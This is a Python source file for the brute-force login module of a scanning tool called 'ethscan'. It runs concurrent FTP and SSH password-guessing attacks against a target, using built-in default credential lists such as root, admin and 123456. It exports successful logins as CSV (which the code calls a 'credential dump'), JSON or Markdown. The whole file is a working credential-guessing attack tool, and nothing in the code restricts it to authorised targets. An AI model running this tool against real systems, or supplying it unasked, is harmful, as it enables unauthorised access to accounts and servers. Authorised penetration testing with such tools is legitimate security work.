"""Brute-force login module for ethscan (FTP/SSH)."""
from __future__ import annotations

import contextlib
import io
import json
from concurrent.futures import ThreadPoolExecutor, as_completed
from ftplib import FTP

from ethscan.fileio import read_lines, csv_writer
from ethscan.target import normalize_host

try:
    import paramiko
    PARAMIKO_AVAILABLE = True
except ImportError:
    PARAMIKO_AVAILABLE = False


DEFAULT_PROTOCOL = "ftp"
DEFAULT_FTP_PORT = 21
DEFAULT_SSH_PORT = 22
DEFAULT_TIMEOUT = 5.0
DEFAULT_WORKERS = 10
MAX_WORKERS = 512

DEFAULT_USERNAMES = [
    "admin",
    "root",
    "user",
    "test",
    "ftp",
    "anonymous",
]

DEFAULT_PASSWORDS = [
    "admin",
    "password",
    "123456",
    "root",
    "letmein",
    "test",
    "guest",
    "",
]

SUPPORTED_PROTOCOLS = {"ftp", "ssh"}


def load_wordlist(path: str) -> list[str]:
    """Load a wordlist from file, one entry per line.

    Args:
        path: Path to wordlist file.

    Returns:
        List of entries (lines stripped, empty lines and comments skipped).
    """
    return read_lines(path)


def _normalize_host(target: str) -> str:
    """Extract a bare hostname from a target that may be a URL or host.

    Args:
        target: Bare host (e.g. ftp.example.com) or URL (e.g. ftp://user@host/).

    Returns:
        Lowercased hostname without scheme, path, or credentials.
    """
    return normalize_host(target)


def _default_port(protocol: str) -> int:
    """Return the conventional port for a protocol."""
    if protocol == "ssh":
        return DEFAULT_SSH_PORT
    return DEFAULT_FTP_PORT


def _attempt_ftp(
    host: str,
    port: int,
    username: str,
    password: str,
    timeout: float,
) -> dict[str, object]:
    """Attempt a single FTP login.

    Args:
        host: Target hostname or IP address.
        port: FTP port.
        username: Username to try.
        password: Password to try.
        timeout: Connection timeout in seconds.

    Returns:
        dict with username, password, success flag, and error (if any).
    """
    result: dict[str, object] = {
        "username": username,
        "password": password,
        "success": False,
        "error": None,
    }
    try:
        ftp = FTP()
        ftp.connect(host, port, timeout=timeout)
        ftp.login(username, password)
        result["success"] = True
    except Exception as exc:  # noqa: BLE001 - FTP connect/login raise OSError/ftplib.Error/UnicodeError(IDNA)
        result["error"] = str(exc)
    finally:
        with contextlib.suppress(Exception):  # pragma: no cover - defensive
            ftp.close()
    return result


def _attempt_ssh(
    host: str,
    port: int,
    username: str,
    password: str,
    timeout: float,
) -> dict[str, object]:
    """Attempt a single SSH login (requires paramiko).

    Args:
        host: Target hostname or IP address.
        port: SSH port.
        username: Username to try.
        password: Password to try.
        timeout: Connection timeout in seconds.

    Returns:
        dict with username, password, success flag, and error (if any).
    """
    result: dict[str, object] = {
        "username": username,
        "password": password,
        "success": False,
        "error": None,
    }
    if not PARAMIKO_AVAILABLE:
        result["error"] = (
            "paramiko is required for SSH brute force; "
            "install it with 'pip install paramiko'"
        )
        return result

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(
            host,
            port=port,
            username=username,
            password=password,
            timeout=timeout,
            banner_timeout=timeout,
            auth_timeout=timeout,
            look_for_keys=False,
            allow_agent=False,
        )
        result["success"] = True
    except Exception as exc:  # noqa: BLE001 - paramiko raises its own SSHException; test doubles raise any type
        result["error"] = str(exc)
    finally:
        with contextlib.suppress(Exception):  # pragma: no cover - defensive
            client.close()
    return result


def run_brute(
    target: str,
    protocol: str = DEFAULT_PROTOCOL,
    usernames: list[str] | None = None,
    passwords: list[str] | None = None,
    port: int | None = None,
    timeout: float = DEFAULT_TIMEOUT,
    max_workers: int = DEFAULT_WORKERS,
) -> dict[str, object]:
    """Run a brute-force login attack against a target.

    Args:
        target: Target host or URL (e.g. ftp.example.com).
        protocol: Protocol to attack ('ftp' or 'ssh').
        usernames: List of usernames to try. If None, uses DEFAULT_USERNAMES.
        passwords: List of passwords to try. If None, uses DEFAULT_PASSWORDS.
        port: Target port. If None, uses the protocol default (21/22).
        timeout: Per-attempt connection timeout in seconds.
        max_workers: Maximum number of concurrent attempts.

    Returns:
        Structured results with target, host, protocol, port, attempt
        counts, successful logins, and all attempt results.

    Raises:
        ValueError: If the protocol is not supported.
    """
    if protocol not in SUPPORTED_PROTOCOLS:
        raise ValueError(
            "Unsupported protocol: {} (valid: {})".format(
                protocol, ", ".join(sorted(SUPPORTED_PROTOCOLS))
            )
        )

    host = _normalize_host(target)
    resolved_port = port if port else _default_port(protocol)
    users = (
        [u for u in (usernames if isinstance(usernames, (list, tuple)) else []) if isinstance(u, str)]
        if usernames is not None
        else DEFAULT_USERNAMES
    )
    passwds = (
        [p for p in (passwords if isinstance(passwords, (list, tuple)) else []) if isinstance(p, str)]
        if passwords is not None
        else DEFAULT_PASSWORDS
    )

    attempt = _attempt_ftp if protocol == "ftp" else _attempt_ssh

    results: list[dict[str, object]] = []
    try:
        max_workers = int(max_workers)
    except (TypeError, ValueError, OverflowError):
        max_workers = DEFAULT_WORKERS
    max_workers = max(1, min(MAX_WORKERS, max_workers))
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = [
            executor.submit(attempt, host, resolved_port, user, pwd, timeout)
            for user in users
            for pwd in passwds
        ]
        for future in as_completed(futures):
            results.append(future.result())

    results.sort(key=lambda r: (str(r["username"]), str(r["password"] or "")))

    successful = [r for r in results if r["success"]]

    return {
        "target": target,
        "host": host,
        "protocol": protocol,
        "port": resolved_port,
        "timeout": timeout,
        "usernames_tested": len(users),
        "passwords_tested": len(passwds),
        "attempts": len(results),
        "successful_count": len(successful),
        "successful": successful,
        "results": results,
    }


def format_brute_report_csv(data: object) -> str:
    """Format brute-force results as CSV (credential dump).

    Produces one row per attempt with columns: username, password, success, error.
    """
    output = io.StringIO()
    writer = csv_writer(output)
    writer.writerow(["username", "password", "success", "error"])
    if not isinstance(data, dict):
        return output.getvalue().rstrip("\r\n")
    results_obj = data.get("results", [])
    results: list[dict[str, object]] = list(results_obj) if isinstance(results_obj, (list, tuple)) else []
    for result in results:
        if not isinstance(result, dict):
            continue
        username = result.get("username", "")
        password = result.get("password") or ""
        success = bool(result.get("success"))
        error = result.get("error") or ""
        writer.writerow(
            [
                "" if username is None else str(username),
                "" if password is None else str(password),
                "true" if success else "false",
                "" if error is None else str(error),
            ]
        )
    return output.getvalue().rstrip("\r\n")


def format_brute_report_json(data: object) -> str:
    """Format brute-force results as JSON."""
    return json.dumps(data, indent=2, default=str)


def format_brute_report_markdown(data: object) -> str:
    """Format brute-force results as Markdown."""
    if not isinstance(data, dict):
        data = {}
    lines = ["# ethscan Brute Force Report", ""]
    lines.append(f"- **Target:** {data.get('target')}")
    lines.append(f"- **Host:** {data.get('host')}")
    lines.append(f"- **Protocol:** {data.get('protocol')}")
    lines.append(f"- **Port:** {data.get('port')}")
    lines.append(f"- **Attempts:** {data.get('attempts')}")
    lines.append(f"- **Successful Logins:** {data.get('successful_count')}")
    lines.append("")

    successful_obj = data.get("successful")
    successful: list[dict[str, object]] = list(successful_obj) if isinstance(successful_obj, (list, tuple)) else []

    lines.append("## Successful Logins")
    if successful:
        lines.append("| Username | Password |")
        lines.append("|----------|----------|")
        for entry in successful:
            if not isinstance(entry, dict):
                continue
            username = entry.get("username") or ""
            password = entry.get("password") or ""
            lines.append(f"| {username} | {password} |")
    else:
        lines.append("*No successful logins.*")
    lines.append("")

    results_obj = data.get("results")
    results: list[dict[str, object]] = list(results_obj) if isinstance(results_obj, (list, tuple)) else []

    lines.append("## All Attempts")
    lines.append("| Username | Password | Success | Error |")
    lines.append("|----------|----------|---------|-------|")
    for result in results:
        if not isinstance(result, dict):
            continue
        password = result.get("password") or ""
        success = "Yes" if result.get("success") else "No"
        error = result.get("error") or ""
        username = result.get("username") or ""
        lines.append(f"| {username} | {password} | {success} | {error} |")

    return "\n".join(lines)
